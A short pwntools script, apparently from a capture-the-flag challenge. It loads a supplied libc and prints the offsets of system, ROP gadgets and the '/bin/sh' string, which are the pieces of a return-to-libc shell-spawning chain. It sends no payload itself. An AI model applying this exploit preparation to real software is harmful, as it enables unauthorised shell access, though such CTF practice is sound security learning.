from pwn import *

r = process("./dist/share/chal")

libc = ELF("./dist/remote_libc.so.6")
rop = ROP(libc)

system_offset = libc.sym["system"]
pop_rdi_offset = rop.find_gadget(["pop rdi", "ret"]).address
ret_offset = rop.find_gadget(["ret"]).address
binsh_offset = next(libc.search(b"/bin/sh\x00"))

print("libc_system = libcbase + ", hex(system_offset))
print("pop_rdi = libcbase + ", hex(pop_rdi_offset))
print("ret = libcbase + ", hex(ret_offset))
print("binsh = libcbase + ", hex(binsh_offset))

r.close()